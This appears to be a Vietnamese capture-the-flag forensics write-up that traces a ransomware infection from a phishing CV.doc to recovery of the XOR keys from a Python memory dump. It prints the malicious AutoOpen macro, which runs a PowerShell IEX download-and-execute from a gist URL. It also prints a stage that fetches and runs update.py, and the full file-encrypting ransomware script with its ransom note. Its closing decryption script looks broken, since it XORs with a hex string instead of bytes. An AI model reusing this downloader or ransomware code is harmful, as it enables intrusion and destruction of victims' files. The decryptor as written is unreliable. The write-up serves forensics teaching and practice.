## Recruitment
Chúng ta có một file zip chứa file python dump và các tệp của người dùng.

Có thể thấy rằng các tệp trong thư mục 'Importance' đã bị mã hóa với đuôi là '.enc', cùng với một file `note.txt`.

![](./assets/20261213184633.png)




Từ đó, ta có thể kết luận rằng người dùng đã bị nhiễm mã độc mã hóa dữ liệu.

Kiểm tra thư mục Desktop, ta thấy một tệp có vẻ là hồ sơ được gửi và ở cuối có đính kèm 1 file `CV.zip`

![](./assets/20261214140144.png)


![](./assets/1.png)



Khi đọc tệp này ta tìm được mật khẩu để giải nén file ZIP và `Content-Transfer-Encoding: base64`

`*PASSWORD for ZIP file: cbdbcdasiuwehuiewhfiuhecd*`

Vì vậy ta chép dữ liệu của file CV vào một tệp, giải mã base64 rồi giải nén file ZIP

![](./assets/20261213191818.png)



Ở đây ta thấy một file được gửi đi đó là `CV.doc`

Có vẻ người dùng đã bị nhiễm mã độc sau khi nhấn “Enable Content” trong file CV.doc.

Ta dùng VirusTotal để xác định loại mã độc trong file đó:

![](./assets/20261213192229.png)



Từ đây ta tìm kiếm trên google về 'downloader.heur2/w97m'

![](./assets/20261213192342.png)



Đây là một loại mã độc được giấu trong macro của file DOC.
Tìm hiểu thêm trên google, ta có thể dùng `oletools` toolkit để phân tích các loại file này.

![](./assets/20261214141353.png)
![](./assets/20261213192913.png)


Khi sử dụng lệnh `$ olevba CV.doc` thì ta thấy một đoạn mã độc sau:

```
Sub AutoOpen()
    Call x

End Sub
Sub x()
    Dim a As Object
    Set a = CreateObject("WScript.Shell")
    a.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -Command ""IEX(New-Object Net.WebClient).DownloadString('https://gist.github.com/erin2483921/2236f261401a73a2439f3686e4fb6687/raw')"
End Sub
```

Mã độc này lấy code từ 'https://gist.githubusercontent.com/erin2483921/2236f261401a73a2439f3686e4fb6687/raw'

![](./assets/20261213193255.png)



Sử dụng cyberchef để giải mã, ta tìm được script của mã độc

![](./assets/20261213193348.png)



``` python
$url = 'https://gist.githubusercontent.com/erin2483921/b088f0ed0f7e366f76565290fb7576de/raw/update.py'
$outputPath = Join-Path $env:TEMP 'update.py'

Invoke-WebRequest -Uri $url -OutFile $outputPath
& py -3 $outputPath

```

Nội dung của script:

```python

import ctypes,os,sys,time
import traceback
KEY32=ctypes.windll.Kernel32
KEY32.VirtualAlloc.restype=ctypes.c_void_p
KEY32.VirtualAlloc.argtypes=[ctypes.c_void_p,ctypes.c_size_t,ctypes.c_ulong,ctypes.c_ulong]
m,r,p=0x1000,0x2000,0x04
s_name="update.py"
KEY_size=32
f_size=60
marker=b'\xAA\xBB\xCC\xDD\xEE\xFF\x11\x22'

def encrypt(d,KEY):
    if not KEY:return b''
    o=bytearray()
    KEYl=len(KEY)
    for i,b in enumerate(d):o.append(b^KEY[i%KEYl])
    return bytes(o)

def note():
    return """
<==================================================================
                    !!! HI !!!
<==================================================================

Your networK has been breached and all your files have been encrypted.
Do not waste your time attempting to recover them. We use a military-
grade encryption algorithm that is impossible to breaK =))

There is no way to restore your file.

Sincerely,
Nobody

<==================================================================
    [System is locKEYed. Awaiting further commands...]
<==================================================================
"""
def run():
    pth = "C:\\Users\\Public\\Importance\\"
    f_list=[f for f in os.listdir("C:\\Users\\Public\\Importance\\") if os.path.isfile(os.path.join("C:\\Users\\Public\\Importance",f)) and f!=s_name and not f.endswith('.enc')]
    if not f_list:return
    e_size=f_size+KEY_size+len(marker)
    t_size=4+(len(f_list)*e_size)
    m_ptr=KEY32.VirtualAlloc(None,t_size,m|r,p)
    if not m_ptr:sys.exit(1)
    c_off=0
    for f_name in f_list:
        try:
            KEY=os.urandom(KEY_size)
            f_bytes=f_name.encode('utf-8')[:f_size].ljust(f_size,b'\x00')
            blob=f_bytes+KEY+marker
            buff=(ctypes.c_char*len(blob)).from_buffer_copy(blob)
            ctypes.memmove(m_ptr+c_off,buff,len(blob))
            c_off+=e_size
            with open(pth + f_name, "rb") as f_in:
                p_text=f_in.read()
            c_text=encrypt(p_text,KEY)
            with open(pth +f_name+".enc","wb") as f_out:
                f_out.write(c_text)
            os.remove(pth +f_name)

        except OSError: traceback.print_exc()
    os.system('cls' if os.name=='nt' else 'clear')
    print(note())
    with open("C:\\Users\\Public\\Importance\\note.txt", "w") as f:
        f.write(note())
    try:
        while True:time.sleep(3600)
    except KEYeyboardInterrupt:sys.exit(0)
if __name__=="__main__":
    run()

```

  

Script này sử dụng hàm encrypt với KEY để mã hóa các file của người dùng

phân tích hàm decrypt:

```python
def encrypt(d,KEY):
    if not KEY:return b''
    o=bytearray()
    KEYl=len(KEY)
    for i,b in enumerate(d):o.append(b^KEY[i%KEYl])
    return bytes(o)
```

hàm này thực hiện phép xor từng byte dữ liệu với từng byte của KEY

vì phép XOR có tính tự nghịch đảo nên muốn decrypt thì ta cần tìm KEY và XOR thêm 1 lần nữa

phân tích hàm run:

để ý thấy script tạo 1 khối dữ liệu bằng VirtualAlloc

```python
e_size=f_size+KEY_size+len(marker)
t_size=4+(len(f_list)*e_size)
m_ptr=KEY32.VirtualAlloc(None,t_size,m|r,p)
```

  

và

```python
KEY=os.urandom(KEY_size)
f_bytes=f_name.encode('utf-8')[:f_size].ljust(f_size,b'\x00')
blob=f_bytes+KEY+marker
buff=(ctypes.c_char*len(blob)).from_buffer_copy(blob)
ctypes.memmove(m_ptr+c_off,buff,len(blob))
c_off+=e_size
```

  
nghĩa là script lưu toàn bộ blob gồm f_bytes + KEY + marker vào vùng nhớ cấp phát bằng VirtualAlloc, và phần này sẽ nằm bên trong file `python.exe.dmp`.
để tìm KEY, nhận thấy rằng blob mà script viết vào khối dữ liệu đó sẽ gồm tên file + một số byte 00 và KEY và marker

mà marker là `'\xAA\xBB\xCC\xDD\xEE\xFF\x11\x22'`

=> KEY cần tìm sẽ nằm trước phần marker này

ta sẽ tìm marker trong file dump

![](./assets/20261213212110.png)

Vì KEY length là 32 nên KEY cho mỗi file sẽ là 32 bytes trước chuỗi marker 'AA BB CC DD EE FF 11 22'

=> KEY của flag.txt:

![](./assets/20261213212331.png)

'0xC4 0x98 0x50 0xC3 0xB6 0x8F 0xB2 0x5F 0x6B 0x92 0xAD 0x41 0x4F 0xA0 0x99 0xA4 0xE2 0x37 0xAB 0x30 0xBC 0xA0 0xD0 0xA6 0x19 0x83 0x69 0x97 0x10 0x00 0x86 0x22'

 
muốn decrypt ta có thể sử dụng cyberchef hoặc viết 1 script như sau:

```python
import os

KEY = "C49850C3B68FB25F6B92AD414FA099A4E237AB30BCA0D0A61983699710008622"

with open("flag.txt.enc", "rb") as fin:
    data = fin.read()
o = bytearray()
for i, b in enumerate(data):
    o.append(b ^ KEY[i % 32])
print(o.decode("utf-8"))

```

  

Flag: **W1{Th1s_1S_4_R3w4rd_4_rev0v3r1ng!@#$%!%@$%!^!&}**
